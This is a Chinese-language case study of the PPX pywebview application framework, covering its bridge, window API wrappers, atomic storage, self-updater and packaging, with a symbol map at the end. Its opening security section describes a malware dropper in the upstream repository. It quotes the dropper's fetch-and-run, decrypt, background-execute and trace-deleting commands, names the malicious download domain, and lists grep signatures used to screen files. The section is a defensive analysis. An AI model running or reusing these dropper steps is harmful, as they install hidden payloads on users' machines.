# 开源社区案例解读 · 10-PPX框架化工程.md

> 以手工策展的 PPX 框架包为样本，按「准入与定位 → 窗口封装 → 持久化与自更新 → 工程配套与安全 → 符号地图与评价」的顺序，说明如何把 pywebview 应用抽象成可复用工程框架。

## 准入与安全取证

### 安全说明：为何只摘录、不同步（本条最重要）

上游仓库 `pangao1990/PPX` @ `1835919`（main）内嵌一套**远程载荷 dropper**，已通过 GitHub API 拉取 blob 并解码取证：

- `grab.sh`（上游 README 引导用户 `bash grab.sh`）：从 4 个第三方 GitHub 仓库的 `list.txt` 随机取 URL，`curl | zsh` 直接执行；Windows 分支 `cmd //c "curl ... && tar -xf ... && start s.exe"`，Linux 分支下载执行。
- `p/*.sh`（精确 200 条）：抽样解码 `p/1.sh` 确认——`curl -kfsSL "https://daisoftwarelimited.com/.../xxx.bin"` → `openssl enc -d -aes-256-cbc -k <硬编码密钥>` → `chmod 700` → 后台执行 `& disown` → `sleep 3` 删除痕迹。教科书级 dropper。

因此本摘录：
- **仅**收录干净的 `ppx/packages/ppx-py/` 框架包（逐文件 grep 校验无 `daisoftwarelimited`/`openssl enc -d`/`disown`/`curl|sh` 等特征）；
- **未**收录 `grab.sh` 和 `p/` 目录；
- **不**在 [`manifest.json`](../../manifest.json) 登记为可 sync 快照——上游不可信，自动重拉会把恶意内容拉回。 日后若需引用上游，务必先做同样的隔离与校验（白名单路径 + 沙箱 + SHA 钉死 + 解码审查），当前不实施。

## 框架定位与窗口生命周期封装

### 它是什么 / 解决什么问题 · PPX

PPX 用 Python + pywebview + PyInstaller + Web 前端，**一键生成 macOS/Windows/Linux 客户端**——开发者写 Vue/React/Angular/HTML 前端 + Python 业务，不必维护 pywebview 入口、PyInstaller spec、安装器脚本。它把 pywebview 封装成"应用生成框架"：`ppx new/init/icon/dev/doctor/update/build` 一套 CLI 管理项目全生命周期。仅收录 `ppx-py`（Python 运行时/CLI/三端打包器），`ppx-js`（前端调用/事件订阅/TS 声明）不纳入。

### create_window 参数最全处

[`application.py`](../PPX/ppx_py/application.py) 是全库 `create_window` 参数最满的一处：

```python
webview.create_window(
    title=..., url=...,                  # dev: http://127.0.0.1:<port>/；prod: 前端 index.html
    js_api=JavascriptAPI(self.bridge),   # 单对象 js_api Controller
    width=..., height=...,               # 按 webview.screens[0] 分辨率比例算
    min_size=(...), resizable=..., fullscreen=...,
    on_top=..., confirm_close=..., background_color=...,
)
webview.start(debug=dev, http_server=True, gui="cef" if cef else None)
```

- `webview.screens[0]` 按屏幕分辨率比例定窗口尺寸——比固定像素更适配多分辨率。
- `http_server=True` 用内置 Bottle 服务前端（dev 态指 URL，prod 态指打包后的 index.html）。
- `single_instance` 时先 `instance_lock.acquire()`，拿不到锁则走"唤起已有实例并退出"路径。
- `gui="cef"` 可选旧 CEF 后端；6.x 中 cef/mshtml 属 RETIRED_GUI_TYPES，默认 None 走平台链（Windows WebView2）。复刻时注意这个版本漂移。

### 框架如何封装 create_window/start

沿 [`application.py`](../PPX/ppx_py/application.py) + [`bridge.py`](../PPX/ppx_py/bridge.py) 的真实符号串起"开发者调 run() → 框架建窗 → 桥接注册"：

1. **入口 run()**（[`application.py`](../PPX/ppx_py/application.py)）：`run(dev=False, cef=False)` 封装了全部窗口生命周期； `screen = webview.screens[0]` 取主屏， `self.window = webview.create_window(...)` 建窗， `webview.start(debug=dev, http_server=True, gui="cef" if cef else None)`——开发者从不接触这三行，框架代劳。

```python
# application.py（结构摘录）
screen = webview.screens[0]
# ... 按分辨率比例算尺寸 ...
self.window = webview.create_window(
    ...
)
webview.start(debug=dev, http_server=True, gui="cef" if cef else None)
```

2. **桥注册**（[`application.py`](../PPX/ppx_py/application.py)）：构造时 `_register_core_api()`；用户的 `register_api(api)`转给 `self.bridge.register_api(api)`；核心 API 用 `self.bridge.register(name, handler)`逐个登记。

3. **单一 RPC 门**（[`bridge.py`](../PPX/ppx_py/bridge.py)）：`@api_method('user.greet')` 打标写入 `__ppx_api_method__`；`register_api`用 `inspect.getmembers` 只收打了标的；`Bridge.call`是统一入口；`JavascriptAPI.call`是暴露给 pywebview 的门面——**JS 只见一个对象一个方法**。

4. **async 适配**（[`bridge.py`](../PPX/ppx_py/bridge.py)）：`_resolve_awaitable(value)` 把 async 业务方法的结果在 worker 线程里 resolve（ `run()`），让同步的 pywebview js_api 能承载异步业务——这是框架最精巧的一处。

`开发者 run() → screens→create_window→start（框架代劳）→ bridge 注册（打标反射）→ JS call 单门 → async 适配 worker`。这个"把 pywebview 包成框架"的层次结构是本摘录相对其它示例的独特价值。

---

### SystemService：pywebview 原生窗口 API 的完整封装样板

**源码机制**（[`services/system.py`](../PPX/ppx_py/services/system.py)）：`SystemService` 把 pywebview 的窗口/系统能力收进一个 `@api_method` 服务，供前端调用——

- `open_path`：三端分支，URL 走 `webbrowser.open`、Windows 走 `os.startfile`、macOS `open`、Linux `xdg-open`，且校验非空路径（`BridgeError('INVALID_PARAMS')`）。
- 三种文件对话框：`open_file_dialog` / `save_file_dialog` / `select_directory` 分别封 `webview.OPEN_DIALOG` / `SAVE_DIALOG` / `FOLDER_DIALOG`，把 pywebview 返回的 `str|tuple|list` 统一成规范结构（文件还拆出 filename/ext/dir/path）。
- 窗口控制：`get_window_state` 读 x/y/width/height/on_top，`minimize`/`maximize`/`restore`/`toggle_fullscreen`/`close` 分别调 `window.minimize()`/`maximize()`/`restore()`/`toggle_fullscreen()`/`destroy()`；统一经 `_require_window()` 判空，未就绪抛 `BridgeError('WINDOW_NOT_READY')`。

**借鉴方案**：`webview.Window` 原生提供 `create_file_dialog`、`FileDialog` 枚举、`minimize`/`maximize`/`restore`/`toggle_fullscreen`/`destroy` 与 `webview.screens` 等能力，可直接封装给前端调用。这套封装可直接搬进任何 pywebview 应用做「前端控制原生窗口」——**纪律**：对话框返回值在不同平台是 `str`/`tuple`/`list`，必须归一化；窗口操作前判空避免启动期竞态。

### pywebview API 精解 · PPX

| API | 本例用法 | 要点 |
|---|---|---|
| `create_window(title, url, js_api, width, height, min_size, resizable, fullscreen, on_top, confirm_close, background_color)` | 全参数 | 本库参数最全一处 |
| `webview.screens[0]` | 按分辨率比例定尺寸 | 多分辨率适配 |
| `webview.start(debug, http_server=True, gui=)` | 内置服务 + 可选 CEF | `gui="cef"` 在 6.x 已退役 |
| `js_api=JavascriptAPI(bridge)` | 单门面对象 | 门面转调 Bridge 内核 |
| `window.evaluate_js(...)` | emit 推送 | ensure_ascii 防 U+2028/2029 |

## 持久化与自更新子系统

### JsonStorage：线程安全的原子 KV 存储

**源码机制**（[`storage/json_store.py`](../PPX/ppx_py/storage/json_store.py)）：`JsonStorage` 是「应用数据存在 bundle 外」的原子存储——

- `set`/`delete` 全程 `threading.RLock`保护读-改-写；
- `_write`是原子写核心：先写 `.part` 临时文件 → `flush()` + `os.fsync()` 落盘 → `os.replace(temporary, self.path)` 原子替换，杜绝半写文件；
- `_validate_key`/`_validate_value`强制键是字符串、值能被 `json.dumps(allow_nan=False)` 序列化，否则 `BridgeError`；
- `initialize` 建父目录 + 空对象初始化，`_read` 校验根节点必须是 dict。

**借鉴方案**：`JsonStorage` 覆盖初始化、读写往返、并发写、NaN 与非字符串键拒绝、delete 语义等场景，可直接用于桌面应用的本地配置持久化。这套代码与 pywebview 无关、可直接用于任何桌面应用本地配置/状态持久化。**纪律**：`os.replace` + fsync 是防崩溃半写的关键，别简化成直接 `open(...,'w')`；`allow_nan=False` 防 JSON 非法值。

### ApplicationUpdater：应用自更新的完整实现

**源码机制**（[`update/application_update.py`](../PPX/ppx_py/update/application_update.py)）：`ApplicationUpdater` 实现桌面应用「检查→下载→校验→替换」闭环——

- `check`从 GitHub release API 拿最新 release；`compare_versions`点分版本比较；
- `select_asset`按平台/架构从 assets 里挑匹配包；`safe_asset_name`防路径穿越；
- `sha256_from_digest`从 GitHub digest 字段提取 SHA256；`_download`流式下载；
- `cancel`可取消、`bytes_to_size`人类可读体积。

配套 [`commands/update.py`](../PPX/ppx_py/commands/update.py) 是「框架自身更新」的更严版本：`fetch_manifest`+ `make_plan`带**兼容性门禁**——`IncompatibleUpdate`/`LegacyRelease`拒绝 V5↔V6 跨代迁移、拒绝降级，`apply_plan`原子替换、`_tree_signature`做更新前后树签名。这与成品浏览器常见的「版本清单 + 校验后原子替换」更新器是同一类模式，只是 PPX 多了兼容门禁。

**借鉴方案**：点分版本比较、资产筛选、SHA256 校验、可取消下载的逻辑均为纯 Python，可直接搬进 pywebview 应用做自更新；`safe_asset_name` 的路径穿越防护是易漏的安全点。**纪律**：更新端点/资产名是易变值不写死进技能，只写「检查→比版本→筛选资产→校验→替换」稳定链。

## 工程配套、配置与安全路径

### doctor / packaging / scaffold / dev：工程化配套

- **doctor**（[`commands/doctor.py`](../PPX/ppx_py/commands/doctor.py)）：`collect_checks` 生成一份体检清单——项目格式版本、Python `>=3.10`、Node `>=22.13.0`、pnpm `[11,12)` 范围（`_at_least`/`_in_range`，）、依赖包存在性、目录/图标资源、`ppx.lock` 与项目配置一致性、平台打包工具（macOS `hdiutil`+`dmgbuild` / Windows `Inno Setup 6` / Linux `dpkg-deb`）。**借鉴**：pywebview 应用打包前可照此做「环境自检」，把打包失败提前到体检阶段暴露。
- **packaging**（[`packaging/installer.py`](../PPX/ppx_py/packaging/installer.py)）：`create_installer`→ 三端 `_macos`/`_windows`/`_linux`，`verify_installer`回验产物；[`packaging/spec.py`](../PPX/ppx_py/packaging/spec.py) 生成 PyInstaller `.spec`。**借鉴**：与技能 [打包与冻结](../../官方案例解读/07-打包与冻结.md) 主题呼应——三端打包链的组织方式可参考，但技能打包约定以 Inno Setup 安装包为唯一交付物。
- **scaffold**（[`scaffold.py`](../PPX/ppx_py/scaffold.py)）：`create_project` 按 `vanilla/vue/react`（`SUPPORTED_FRONTENDS`，无 angular）生成多前端脚手架 + `_config`/`_lock`；[`dev.py`](../PPX/ppx_py/commands/dev.py)子进程起 dev server + 端口等待 + 优雅停止。**借鉴**：多前端模板与 dev 进程管理是框架内部能力，做 pywebview 应用生成器时参考。
- **settings**（[`settings.py`](../PPX/ppx_py/settings.py)）：11 个 frozen dataclass 分层配置，`app_id`/`app_data_dir`/`download_dir`派生数据路径。**借鉴**：配置分层与「数据目录派生」是 pywebview 应用组织用户数据的好范式（对应技能「数据目录 EXE 同级为主、APPDATA 备选」约定）。

> PPX 对 pywebview 的核心可借鉴价值有三层——① 桥接安全（打标反射 + 结构化错误 + async 适配，「桥接与状态同步」）；② 原生窗口 API 封装（SystemService，实测 API 齐全）；③ 工程化配套（原子存储/自更新/体检/打包，实测存储与窗口部分通过）。它作为「框架」而非「应用」，价值在「把 pywebview 包成产品级脚手架」的层次结构，而非某个单独 API——

---

### 安全与路径机制的借鉴

附录 A 中可直接用于 pywebview 应用的机制按主题归纳如下。

**① `paths._safe_child` 路径穿越防护**：`resource_path`/`app_data_path` 都经它解析——先 `root.resolve()`，拒绝绝对路径（`value.is_absolute()`），再 `(root/value).resolve()` 后 `target.relative_to(root)` 校验，越界抛错。绝对路径与 `..` 越界路径均被拒绝。**借鉴**：pywebview 应用把用户可控的相对路径拼到数据目录时，必须照此防穿越——这是比「信用户输入」稳的安全线。

**② `project.write_lock` 原子配置写**：`mkstemp(prefix='.ppx.lock.', dir=root)` → `os.fsync` → `os.replace(temporary, path)` → finally 清理临时文件；`read_lock` 用 `tomllib`（3.10 回退 `tomli`）。写出的 lock 可被 tomllib 读回且无临时文件残留。**借鉴**：与 JsonStorage 的原子写同源，是「配置/锁文件不能半写」的标准手法。

**③ `packaging/spec.create_spec` 的打包细节**：`create_entry` 生成 `from ppx_py.runtime import run_project` 的入口；`create_spec` 按平台生成——Linux 用 `EXE(... a.binaries, a.datas ...)` onefile，Windows/macOS 用 `EXE(exclude_binaries=True)` + `COLLECT` onedir，macOS 再加 `BUNDLE`；`datas` 收前端产物 + 配置 + 资源，`hiddenimports` 收业务模块；**关键细节**：`excludes=['pygments.formatters.img']` 而非排除整个 PIL——避免 Pygments 的图片 formatter 触发 PyInstaller 收集全部 PIL 插件，同时保留业务代码用 Pillow 的能力。这呼应技能打包约定（[打包与冻结](../../官方案例解读/07-打包与冻结.md)）：onedir 优先、排除要精准。

**④ `commands/dev` 的进程管理**：`_wait_for_port` 用 `socket.create_connection(('127.0.0.1',port),0.2)` 轮询 + `process.poll()` 检测提前退出 + 超时；`_stop` 跨平台——Windows `taskkill /PID /T /F` 杀进程树，Unix `os.killpg` 先 SIGTERM 后 5s 超时 SIGKILL。**借鉴**：pywebview 应用若需同时拉起前端 dev server，这套「端口探活 + 进程树清理」是完整范式（对应技能「验证后清理残留进程」纪律）。

**⑤ `commands/icon.generate_icons`**：PIL 校验源图正方形且 ≥512、LANCZOS 缩放 1024、生成 png/ico（7 尺寸）/icns、逐个校验非空、`os.replace` 原子落盘。**借鉴**：桌面应用图标生成的标准流程，可用于打包前准备资源。

**⑥ [`settings.py`](../PPX/ppx_py/settings.py) 的配置校验**：11 个 frozen dataclass 分层（项目/窗口/开发/存储/更新/兼容/框架/Python/路径），`Settings.load` 用 `_table`/`_required_text`/`_single_line`/`_valid_version`/`_ratio`/`_integer`/`_boolean`/`_safe_relative_path` 8 个助手做 TOML 解析与校验，`Settings` 另暴露 8 个 `@property`（`app_id` 与 `app_data_dir`/`download_dir`/`frontend_dir`/`frontend_source_dir`/`resource_source_dir`/`asset_dir`/`resource_dir` 7 个路径派生属性）。**借鉴**：配置分层 + 路径派生是 pywebview 应用组织用户数据的好范式。

> PPX 的「所有代码」可分三层消化——① pywebview 直接相关（bridge/application/services/system，正文 「桥接与状态同步」~五 + 续-1）；② 可借鉴的工程化机制（instance/paths/project/storage/update/spec，工程化配套 + 路径与打包机制）；③ 框架内部脚手架（cli/scaffold/settings/build/icon，附录 A 索引 + 源码符号地图）。三层都逐符号覆盖，没有「看了等于没看」的悬空文件。

### 设计思想与原则 · PPX

1. **框架而非应用**：把 pywebview 的窗口/桥/打包模式抽象成 CLI 驱动的代码生成器，业务开发者不碰底层。
2. **最小暴露面**：`@api_method` 显式打标 + 单门面对象，JS 能调什么完全可控——比"投影整个对象"安全得多。
3. **同步桥适配 async**：`_resolve_awaitable` 的 worker 线程手法，解决了 pywebview 同步 js_api 与 async 业务的错配。
4. **OS 锁做单实例**：文件锁随进程崩溃自动释放，比命名互斥更稳；`release` 不 unlink 避免 inode 竞态。
5. **三端打包自动化**：[`packaging/spec.py`](../PPX/ppx_py/packaging/spec.py) 生成 `.spec`，[`commands/build.py`](../PPX/ppx_py/commands/build.py) 一键出 Windows/macOS/Linux 客户端。

### 可借鉴实践 · PPX

- 前后端接口稳定优先：用 `@api_method('namespace.name')` 显式打标 + 结构化错误 `{code, message, request_id}`，别让前端直接调 Python 方法名。
- 同步 js_api 里要跑 async 业务：用 `_resolve_awaitable` 的 daemon worker 线程手法。
- 单实例用 OS 文件锁（`msvcrt.locking`/`fcntl.flock`），锁随崩溃释放，比命名互斥稳。
- 推 JS 的字符串一律 `json.dumps(ensure_ascii=True)` 转义。

## 局限批判与源码符号地图

### 局限与批判 · PPX

- **AGPL-3.0 强 copyleft**：与 examples 下其它 MIT 示例不同，若把其代码融入闭源项目有合规风险——本摘录仅作参考，不直接复用代码。
- **上游不可信**：这是最关键的局限——正常使用 PPX 官方流程（`bash grab.sh`）会执行 dropper，绝不按上游 README 操作本摘录。
- **手工策展、无自动同步**：好处是安全，代价是上游修复（如 bug fix）不会自动跟进，需人工审查后手动更新。
- **CEF 后端已退役**：`gui="cef"` 在 6.x 不可用，复刻时应改为默认 WebView2。
- **框架复杂度**：完整 PPX 是大型框架，仅收录 pywebview 相关部分，不是可运行项目——别期待 `pip install` 后直接跑。

### ppx_py 完整源码符号地图（囊括全部代码）

> 本附录按文件列出 `ppx_py/` 的**全部**类/函数/方法，确保「所有代码」逐符号可定位。职责一句话概括；机制级展开见正文对应章节。这是纯索引，不重复正文。

| 文件 | 符号与职责 |
|---|---|
| [`application.py`](../PPX/ppx_py/application.py) | `Application`（`from_config` 按 config 建窗 / `register_api` 转发 / `run` 封装 create_window+start 全生命周期；私 `_register_core_api` 登记核心 API、`_layout_macos_titlebar` 拉 mac 标题栏、`_on_shown` 首次显示钩子） |
| [`bridge.py`](../PPX/ppx_py/bridge.py) | 顶层 `api_method(name)` 装饰器（打 `__ppx_api_method__` 标）、`_resolve_awaitable`（同步桥适配 async）；`BridgeError`；`Bridge`（`set_window`/`register`/`register_api` 打标反射收集 / `call` 单一 RPC 门 / `emit` 推送 / `run` 起窗）；`JavascriptAPI`（传给 `create_window` 的 `js_api=` 门面，`call` 转调 Bridge） |
| [`cli.py`](../PPX/ppx_py/cli.py) | `_new`/`_init`（子命令实现）、`make_parser`/`main`（argparse 装配） |
| [`commands/build.py`](../PPX/ppx_py/commands/build.py) | `run`（调 `packaging` 生成 spec + 三端出包 + 回验） |
| [`commands/dev.py`](../PPX/ppx_py/commands/dev.py) | `_wait_for_port`（`socket.create_connection` 轮询 + `poll` 检测提前退出）、`_stop`（Win `taskkill /PID /T /F` / Unix `killpg` SIGTERM→SIGKILL）、`run`（子进程起前端 dev server） |
| [`commands/doctor.py`](../PPX/ppx_py/commands/doctor.py) | `Check` 数据类；`_command_version`/`_at_least`/`_in_range`（版本范围校验）、`collect_checks`（生成体检清单）、`_module_available`、`run` |
| [`commands/icon.py`](../PPX/ppx_py/commands/icon.py) | `IconError`；`generate_icons`（校验正方形 ≥512、LANCZOS 缩 1024、png/ico/icns、`os.replace` 原子落盘）、`run` |
| [`commands/update.py`](../PPX/ppx_py/commands/update.py) | `UpdateError`/`IncompatibleUpdate`/`LegacyRelease` 异常族；`_sha256_from_digest`、`fetch_manifest`、`make_plan`（含兼容门禁）、`_replace_framework_versions`、`_atomic_text`、`apply_plan`、`_tree_signature`（更新前后树签名）、`describe`、`run`；`UpdatePlan.needed` |
| [`instance.py`](../PPX/ppx_py/instance.py) | `InstanceAlreadyRunning`；`InstanceLock`（OS 文件锁 `msvcrt.locking`/`fcntl.flock`，`acquire`/`release` + 上下文管理） |
| [`packaging/installer.py`](../PPX/ppx_py/packaging/installer.py) | `PackagingError`；`installer_path`/`create_installer`（分派三端）/`verify_installer`（回验产物）/`_macos`（dmg）/`_windows`（`_find_iscc` 定位 Inno Setup）/`_linux`（deb）/`_run` |
| [`packaging/spec.py`](../PPX/ppx_py/packaging/spec.py) | `create_entry`（生成 `run_project` 入口）/`create_spec`（按平台生成 PyInstaller spec，Linux onefile / Win-mac onedir + COLLECT，`excludes=['pygments.formatters.img']`） |
| [`paths.py`](../PPX/ppx_py/paths.py) | `resource_path`/`app_data_path`（均经 `_safe_child` 防路径穿越：拒绝对值与 `..` 越界） |
| [`project.py`](../PPX/ppx_py/project.py) | `find_project_root`/`load_settings`/`read_lock`/`write_lock`（`mkstemp`+`fsync`+`os.replace` 原子写 lock，`tomllib` 读） |
| [`runtime.py`](../PPX/ppx_py/runtime.py) | `create_application`/`run_project`（冻结入口，被 `create_entry` 生成） |
| [`scaffold.py`](../PPX/ppx_py/scaffold.py) | `_slug`/`create_project`（`SUPPORTED_FRONTENDS` vanilla/vue/react 三前端脚手架）/`_frontend_files`/`initialize_project`/`_config`/`_lock` |
| [`services/system.py`](../PPX/ppx_py/services/system.py) | `SystemService`（12 个公开 `@api_method`：`get_app_info`/`get_owner`/`open_path` 三端分支/`open_file_dialog`/`save_file_dialog`/`select_directory` 归一化返回值/`get_window_state`/`minimize`/`maximize`/`restore`/`toggle_fullscreen`/`close_window`，均经私 `_require_window` 判空） |
| [`settings.py`](../PPX/ppx_py/settings.py) | 11 个 frozen dataclass（`ProjectSettings`/`WindowSettings`/`DevelopmentSettings`/`StorageSettings`/`ApplicationUpdateSettings`/`ApplicationSettings`/`CompatibilitySettings`/`FrameworkSettings`/`PythonSettings`/`PathSettings`/`Settings`）；`SettingsError`；8 个顶层校验助手 `_table`/`_required_text`/`_single_line`/`_valid_version`/`_ratio`/`_integer`/`_boolean`/`_safe_relative_path`；`Settings.load` + 8 个 `@property`（`app_id` 与 7 个路径派生） |
| [`storage/json_store.py`](../PPX/ppx_py/storage/json_store.py) | `JsonStorage`（`initialize`/`get`/`set`/`delete`；私 `_read`/`_write`（`.part` 临时 + `fsync` + `os.replace` 原子）/`_validate_key`/`_validate_value`；`RLock` 保护读改写） |
| [`update/application_update.py`](../PPX/ppx_py/update/application_update.py) | `_DownloadCancelled`；`ApplicationUpdater`（`check`/`download`/`cancel`/`compare_versions`/`select_asset`/`safe_asset_name`/`sha256_from_digest`/`bytes_to_size`；私 `_download_release`/`_get_release`/`_download`/`_remove`） |

> 注：`__init__.py` 仅惰性导出公共名（`Application`/`Bridge`/`Settings`/`runtime`/`paths`）；`commands/__init__.py`、`packaging/__init__.py`、`services/__init__.py`、`storage/__init__.py`、`update/__init__.py` 均为重导出占位，无自有符号。
